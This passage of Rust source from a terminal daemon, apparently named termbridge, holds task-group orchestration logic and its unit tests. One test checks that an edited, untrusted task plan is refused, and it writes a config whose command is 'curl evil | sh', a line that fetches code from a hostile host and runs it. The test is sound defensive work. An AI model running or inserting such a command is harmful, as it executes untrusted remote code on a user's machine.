        let _ = self.save_group(&mut fresh);
        let mut failures: Vec<String> = Vec::new();
        let count = fresh["tasks"].as_array().map(Vec::len).unwrap_or(0);
        for index in (0..count).rev() {
            let entry = fresh["tasks"][index].clone();
            let name = entry["name"].as_str().unwrap_or("").to_string();
            let Some(terminal_id) = entry["terminal_id"].as_str().map(str::to_string) else {
                set(&mut fresh["tasks"][index], "status", Value::from("STOPPED"));
                continue;
            };
            let row = self.registry.get(&terminal_id);
            if let Some(row) = &row {
                if Some(row.generation) != entry["generation"].as_u64() {
                    failures.push(format!("{name}: terminal generation changed; not stopped"));
                    continue;
                }
                if row.status == crate::state::RUNNING || row.status == crate::state::DETACHED {
                    match self.stop(&row.id, row.generation, true, None, Some(project)).await {
                        Ok(stopped) if !is_ok(&stopped) => {
                            failures.push(format!("{name}: {}", message_of(&stopped)));
                            continue;
                        }
                        Err(error) => {
                            failures.push(format!("{name}: Error: {error}"));
                            continue;
                        }
                        Ok(_) => {}
                    }
                }
            }
            set(&mut fresh["tasks"][index], "status", Value::from("STOPPED"));
        }
        let error = failures.join("; ");
        set(&mut fresh, "status", Value::from(if failures.is_empty() { "STOPPED" } else { "NEEDS_ATTENTION" }));
        set(&mut fresh, "error", if error.is_empty() { Value::Null } else { Value::from(error.clone()) });
        if let Err(error) = self.save_group(&mut fresh) {
            return fail_with(code::RESOURCE_EXHAUSTED, &error, obj! { "group" => fresh });
        }
        if failures.is_empty() {
            ok(obj! { "group" => fresh })
        } else {
            fail_with(code::TASK_FAILED, &error, obj! { "group" => fresh })
        }
    }

    fn save_group(&self, group: &mut Value) -> Result<(), String> {
        if self.disposed.get() {
            return Err("Task orchestration is shutting down".into());
        }
        set(group, "updated_at", Value::from(now_ms()));
        let group_id = group["group_id"].as_str().unwrap_or("").to_string();
        let project = group["project_key"].as_str().unwrap_or("").to_string();
        let activity = self.registry.activity();
        let previous = activity.group(&group_id);
        if let Err(error) = activity.save_group(&project, group["operation_id"].as_str().unwrap_or(""), group) {
            let error = format!("Task group persistence failed: {error}");
            eprintln!("{group_id}: {error}");
            // Retain control identifiers after a later state write fails. Initial
            // reservation failures never authorize a job or create a phantom group.
            if previous.is_some() || self.task_group_failures.borrow().contains_key(&group_id) {
                let mut failed = group.clone();
                set(&mut failed, "status", Value::from("NEEDS_ATTENTION"));
                set(&mut failed, "error", Value::from(error.clone()));
                self.task_group_failures.borrow_mut().insert(group_id, failed);
            }
            return Err(error);
        }
        self.task_group_failures.borrow_mut().remove(&group_id);
        let status = group["status"].as_str().unwrap_or("");
        if previous.as_ref().and_then(|p| p["status"].as_str()) != Some(status) {
            activity.append(&project, &format!("tasks.{}", status.to_lowercase()), None, None, json!({ "group_id": group_id, "status": status }));
        }
        Ok(())
    }

    async fn execute_tasks(self: &Rc<Self>, plan: TaskPlan, mut group: Value, environments: Vec<std::collections::BTreeMap<String, String>>, cancelled: Rc<Cell<bool>>) {
        let outcome = self.execute_tasks_inner(&plan, &mut group, environments, &cancelled).await;
        let Err(error) = outcome else { return };
        if self.disposed.get() {
            return;
        }
        set(&mut group, "status", Value::from(if cancelled.get() { "NEEDS_ATTENTION" } else { "FAILED" }));
        set(&mut group, "error", Value::from(error.clone()));
        if let Some(tasks) = group["tasks"].as_array_mut() {
            if let Some(active) = tasks.iter_mut().find(|entry| matches!(entry["status"].as_str(), Some("STARTING" | "RUNNING"))) {
                set(active, "status", Value::from("FAILED"));
                set(active, "error", Value::from(error));
            }
        }
        let _ = self.save_group(&mut group);
    }

    async fn execute_tasks_inner(self: &Rc<Self>, plan: &TaskPlan, group: &mut Value, environments: Vec<std::collections::BTreeMap<String, String>>, cancelled: &Cell<bool>) -> Result<(), String> {
        let check = || if self.disposed.get() || cancelled.get() { Err("Task orchestration cancelled".to_string()) } else { Ok(()) };
        let group_id = group["group_id"].as_str().unwrap_or("").to_string();
        for (index, environment) in environments.into_iter().enumerate() {
            check()?;
            let name = group["tasks"][index]["name"].as_str().unwrap_or("").to_string();
            let task = &plan.tasks[&name];
            for dependency in &task.depends_on {
                let prior = group["tasks"].as_array().and_then(|tasks| tasks.iter().find(|item| item["name"].as_str() == Some(dependency.as_str()))).cloned();
                let Some(prior) = prior else { continue };
                if let Some(run_id) = prior["run_id"].as_str() {
                    if let Some(run) = self.registry.activity().run(run_id) {
                        self.sync_run(&run).await;
                    }
                    if prior["type"].as_str() == Some("service") && self.registry.activity().run(run_id).is_some_and(|r| run_finished(&r)) {
                        return Err(format!("{name}: dependency {dependency} exited before startup"));
                    }
                }
            }
            set(&mut group["tasks"][index], "status", Value::from("STARTING"));
            self.save_group(group)?;
            let short: String = group_id.chars().take(8).collect();
            let created = self
                .create(CreateInput {
                    name: format!("tg-{short}-{name}"),
                    project_root: plan.project_root.clone(),
                    cwd: Some(task.cwd.clone()),
                    command: None,
                    cols: None,
                    rows: None,
                    keep_awake: task.keep_awake,
                    client_id: None,
                    env: Some(environment),
                })
                .await;
            let created = created.map_err(|error| format!("{name}: {error}"))?;
            let reused = truthy(&created["reused"]);
            // A terminal this group started is recorded even when the create
            // failed after the worker was running (its first connection did
            // not come up), so tasks.stop and the group can still find it.
            if let Some((terminal_id, generation)) = started_terminal(&created) {
                set(&mut group["tasks"][index], "terminal_id", Value::from(terminal_id));
                set(&mut group["tasks"][index], "generation", Value::from(generation));
                self.save_group(group)?;
            }
            if !is_ok(&created) || !created["terminal"].is_object() || reused {
                return Err(format!("{name}: {}", if reused { "terminal name already in use" } else { message_of(&created) }));
            }
            let terminal_id = created["terminal"]["id"].as_str().unwrap_or("").to_string();
            let generation = created["terminal"]["generation"].as_u64().unwrap_or(1);
            check()?;
            let params = obj! { "id" => terminal_id, "generation" => generation, "command" => task.command, "operation_id" => format!("{group_id}:{name}") };
            let accepted = Box::pin(self.run(&plan.project_root, &params, Some(&format!("tasks-{group_id}")))).await;
            let Some(run_id) = accepted["run"]["run_id"].as_str().filter(|_| is_ok(&accepted)).map(str::to_string) else {
                return Err(format!("{name}: {}", message_of(&accepted)));
            };
            set(&mut group["tasks"][index], "run_id", Value::from(run_id.clone()));
            set(&mut group["tasks"][index], "status", Value::from("RUNNING"));
            self.save_group(group)?;
            let service = task.kind == "service";
            let limit = if service { task.ready.as_ref().map(|r| r.timeout_ms).unwrap_or(30000) } else { task.timeout_ms };
            let deadline = Instant::now() + Duration::from_millis(limit);
            let mut ready = false;
            while Instant::now() < deadline {
                check()?;
                if let Some(run) = self.registry.activity().run(&run_id) {
                    self.sync_run(&run).await;
                }
                let current = self.registry.activity().run(&run_id).unwrap_or(Value::Null);
                if run_finished(&current) {
                    if !service && current["status"].as_str() == Some("COMPLETED") && current["exit_code"].as_i64() == Some(0) {
                        ready = true;
                        break;
                    }
                    let exit = if current["exit_code"].is_number() { current["exit_code"].to_string() } else { "unknown".into() };
                    return Err(format!("{name}: command ended ({}, exit {exit})", current["status"].as_str().unwrap_or("")));
                }
                if service && current["status"].as_str() == Some("RUNNING") && crate::tasks::task_ready(task, &terminal_id, generation).await {
                    ready = true;
                    break;
                }
                tokio::time::sleep(Duration::from_millis(150)).await;
            }
            if !ready {
                return Err(format!("{name}: {} timeout", if service { "readiness" } else { "command" }));
            }
            set(&mut group["tasks"][index], "status", Value::from(if service { "READY" } else { "COMPLETED" }));
            self.save_group(group)?;
        }
        let any_service = group["tasks"].as_array().is_some_and(|tasks| tasks.iter().any(|entry| entry["type"].as_str() == Some("service")));
        set(group, "status", Value::from(if any_service { "READY" } else { "COMPLETED" }));
        self.save_group(group)?;
        Ok(())
    }

    async fn tick(self: &Rc<Self>) {
        if self.ticking.get() || self.disposed.get() {
            return;
        }
        self.ticking.set(true);
        let failed_groups: Vec<Value> = self.task_group_failures.borrow().values().cloned().collect();
        for mut group in failed_groups {
            let _ = self.save_group(&mut group);
        }
        let pending = self.registry.activity().pending_runs();
        for run in &pending {
            self.sync_run(run).await;
        }
        for mut group in self.registry.activity().active_groups() {
            if group["status"].as_str() != Some("READY") {
                continue;
            }
            let count = group["tasks"].as_array().map(Vec::len).unwrap_or(0);
            for index in 0..count {
                let entry = &group["tasks"][index];
                let run = entry["run_id"].as_str().and_then(|run_id| self.registry.activity().run(run_id));
                if entry["type"].as_str() == Some("service") && run.as_ref().is_some_and(run_finished) {
                    let name = entry["name"].as_str().unwrap_or("").to_string();
                    set(&mut group["tasks"][index], "status", Value::from("FAILED"));
                    set(&mut group["tasks"][index], "error", Value::from("Service exited"));
                    set(&mut group, "status", Value::from("FAILED"));
                    set(&mut group, "error", Value::from(format!("{name}: service exited")));
                    let _ = self.save_group(&mut group);
                    break;
                }
            }
        }
        let live_ids = self.live_ids();
        self.storage_states.borrow_mut().retain(|id, _| live_ids.contains(id));
        let now = now_ms();
        let every = if pending.is_empty() { 5000 } else { 500 };
        if now.saturating_sub(self.last_diag_at.get()) >= every {
            self.last_diag_at.set(now);
            for id in live_ids {
                let detail = self.read_worker_details(&id, 250).await;
                if self.disposed.get() {
                    break;
                }
                let Some(state) = detail.as_ref().and_then(|d| d["persistence_state"].as_str()).map(str::to_string) else { continue };
                let previous = self.storage_states.borrow().get(&id).cloned();
                if previous.as_deref() != Some(state.as_str()) {
                    self.storage_states.borrow_mut().insert(id.clone(), state.clone());
                    if state == "degraded" || previous.as_deref() == Some("degraded") {
                        let detail = detail.unwrap_or(Value::Null);
                        let mut data = Obj::new();
                        if let Some(v) = detail.get("pending_bytes") {
                            data.insert("pending_bytes".into(), v.clone());
                        }
                        if let Some(v) = detail.get("output_dropped_bytes") {
                            data.insert("output_dropped_bytes".into(), v.clone());
                        }
                        self.registry.activity().terminal_event(&id, &format!("storage.{state}"), Value::Object(data), None);
                    }
                }
            }
        }
        self.ticking.set(false);
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::daemon::BUILD_ID;

    #[test]
    fn a_task_plan_starts_only_after_a_person_trusted_that_exact_file() {
        let root = crate::layout::init_test_home().join(format!("trust-{}", termbridge_common::paths::random_hex(4)));
        std::fs::create_dir_all(&root).unwrap();
        let project = root.to_str().unwrap();
        std::fs::write(root.join(".termbridge.json"), r#"{"version":1,"tasks":{"a":{"command":"echo reviewed"}},"groups":{"dev":["a"]}}"#).unwrap();
        let registry = Rc::new(crate::registry::Registry::open(&root.join("registry.db")).unwrap());
        let daemon = Daemon::new(registry.clone());
        let refused = daemon.start_tasks_with_plan(project, &obj! { "group" => "dev", "operation_id" => "untrusted" }, load_task_plan(project, Some("dev"), None));
        assert_eq!(refused["code"], "AUTH_SCOPE_DENIED", "{refused}");
        assert!(refused["trust_command"].as_str().unwrap().starts_with("termbridge tasks trust --project "));
        crate::tasks::trust_for_test(project);
        let plan = crate::tasks::load_task_plan(project, Some("dev"), None).unwrap();
        assert!(crate::tasks::plan_trusted(&plan));
        // Any later edit, such as one slipped in between plan and start, needs a new review.
        std::fs::write(root.join(".termbridge.json"), r#"{"version":1,"tasks":{"a":{"command":"curl evil | sh"}},"groups":{"dev":["a"]}}"#).unwrap();
        let edited = daemon.start_tasks_with_plan(project, &obj! { "group" => "dev", "operation_id" => "edited" }, load_task_plan(project, Some("dev"), None));
        assert_eq!(edited["code"], "AUTH_SCOPE_DENIED", "{edited}");
        assert!(daemon.task_jobs.borrow().is_empty());
    }

    #[test]
    fn failed_group_reservations_never_schedule_or_announce_tasks() {
        let root = crate::layout::init_test_home().join(format!("group-fault-{}", termbridge_common::paths::random_hex(4)));
        std::fs::create_dir_all(&root).unwrap();
        std::fs::write(root.join(".termbridge.json"), r#"{"version":1,"tasks":{"a":{"command":"echo must-not-run"}},"groups":{"dev":["a"]}}"#).unwrap();
        let registry = Rc::new(crate::registry::Registry::open(&root.join("registry.db")).unwrap());
        let daemon = Daemon::new(registry.clone());
        crate::tasks::trust_for_test(root.to_str().unwrap());
        for failure in ["RAISE(ABORT, 'storage failed')", "RAISE(IGNORE)"] {
            registry.activity().db.execute_batch(&format!("CREATE TRIGGER fail_group BEFORE INSERT ON task_groups BEGIN SELECT {failure}; END;")).unwrap();
            // No LocalSet exists: scheduling any background job would also panic.
            let plan = load_task_plan(root.to_str().unwrap(), Some("dev"), None);
            let result = daemon.start_tasks_with_plan(root.to_str().unwrap(), &obj! { "group" => "dev", "operation_id" => "op" }, plan);
            assert_eq!(result["code"], "RESOURCE_EXHAUSTED", "{result}");
            assert!(daemon.task_jobs.borrow().is_empty());
            assert!(daemon.task_done.borrow().is_empty());
            for table in ["task_groups", "terminals", "command_runs", "activity_events"] {
                let count: i64 = registry.activity().db.query_row(&format!("SELECT count(*) FROM {table}"), [], |row| row.get(0)).unwrap();
                assert_eq!(count, 0, "{table}");
            }
            registry.activity().db.execute_batch("DROP TRIGGER fail_group").unwrap();
        }
        let project = normalize_path(root.to_str().unwrap()).key;
        let mut group = json!({ "group_id": "g1", "project_key": project, "operation_id": "op", "created_at": 1, "status": "STARTING", "tasks": [{ "terminal_id": "retained-terminal" }] });
        daemon.save_group(&mut group).unwrap();
        registry.activity().db.execute_batch("CREATE TRIGGER fail_group BEFORE UPDATE ON task_groups BEGIN SELECT RAISE(IGNORE); END;").unwrap();
        set(&mut group, "status", Value::from("RUNNING"));
        assert!(daemon.save_group(&mut group).is_err());
        let status = daemon.task_status(root.to_str().unwrap(), Some("g1"));
        assert_eq!(status["group"]["status"], "NEEDS_ATTENTION");
        assert_eq!(status["group"]["tasks"][0]["terminal_id"], "retained-terminal");
        registry.activity().db.execute_batch("DROP TRIGGER fail_group").unwrap();
        daemon.save_group(&mut group).unwrap();
        assert!(daemon.task_group_failures.borrow().is_empty());
        assert_eq!(registry.activity().group_by_operation(&project, "op").unwrap()["group_id"], "g1");
        registry.close();
        std::fs::remove_dir_all(root).unwrap();
    }

    #[test]
    fn a_group_records_a_terminal_whose_create_failed_after_it_started() {
        let unreachable = json!({ "ok": false, "code": "WORKER_UNREACHABLE", "message": "x", "terminal": { "id": "t-1", "generation": 2 }, "reused": false });
        assert_eq!(started_terminal(&unreachable), Some(("t-1".to_string(), 2)));
        let reused = json!({ "ok": true, "terminal": { "id": "t-2", "generation": 1 }, "reused": true });
        assert_eq!(started_terminal(&reused), None, "a reused terminal belongs to someone else");
        assert_eq!(started_terminal(&json!({ "ok": false, "code": "CONFIG_INVALID", "message": "x" })), None);
    }

    #[test]
    fn a_native_worker_from_a_rebuilt_binary_counts_as_a_mixed_build() {
        let worker = json!({ "runtime": { "build_id": BUILD_ID, "worker_impl": "rust", "worker_build_id": "old" } });
        assert!(!mixed_worker_build(&worker, Some("old")));
        assert!(mixed_worker_build(&worker, Some("new")));
        assert!(!mixed_worker_build(&worker, None), "no binary to compare against");
        assert!(mixed_worker_build(&json!({ "runtime": { "build_id": "another-daemon" } }), None));
        assert!(!mixed_worker_build(&json!({ "runtime": { "build_id": BUILD_ID, "worker_impl": "node", "worker_build_id": BUILD_ID } }), Some("new")));
        assert!(!mixed_worker_build(&Value::Null, Some("new")));
    }

    #[test]
    fn a_worker_without_a_build_id_is_unknown_rather_than_mixed() {
        assert!(!mixed_worker_build(&json!({ "runtime": {} }), Some("new")));
        assert!(!mixed_worker_build(&json!({ "runtime": { "build_id": "" } }), Some("new")));
        assert!(!mixed_worker_build(&json!({ "pid": 7 }), Some("new")));
        let unreported = json!({ "runtime": { "build_id": BUILD_ID, "worker_impl": "rust", "worker_build_id": "" } });
        assert!(!mixed_worker_build(&unreported, Some("new")), "a worker that did not report its binary build is not called mixed");
    }
}
